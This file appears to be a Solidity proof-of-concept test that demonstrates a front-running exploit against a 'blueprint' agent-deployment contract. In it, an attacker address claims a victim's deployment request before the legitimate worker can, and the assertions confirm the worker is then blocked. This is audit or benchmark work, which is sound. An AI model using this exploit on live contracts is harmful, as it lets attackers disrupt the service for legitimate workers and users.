// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_446_L00_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant ATTACKER = address(0xCAFE);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createIssuedRequest(bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            pid,
            "test base64 proposal",
            address(0),
            "app.crestal.network",
            address(mockToken)
        );
    }

    function _submitData(bytes32 pid, bytes32 requestID) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, requestID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createIssuedRequest(pid1);
        bytes32 req2 = _createIssuedRequest(pid2);

        // Legitimate worker accepts the first issued request.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            _submitData(pid1, req1)
        );
        assertTrue(okBefore, "legitimate worker could not accept first request");

        // Attacker front-runs the legitimate worker on the second request.
        _attacker(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // A fresh legitimate worker submission for request #2 must now fail.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerSubmitDeploymentRequest",
            address(blueprint),
            _submitData(pid2, req2)
        );
        assertFalse(okAfter, "attacker did not block legitimate worker");
    }
}
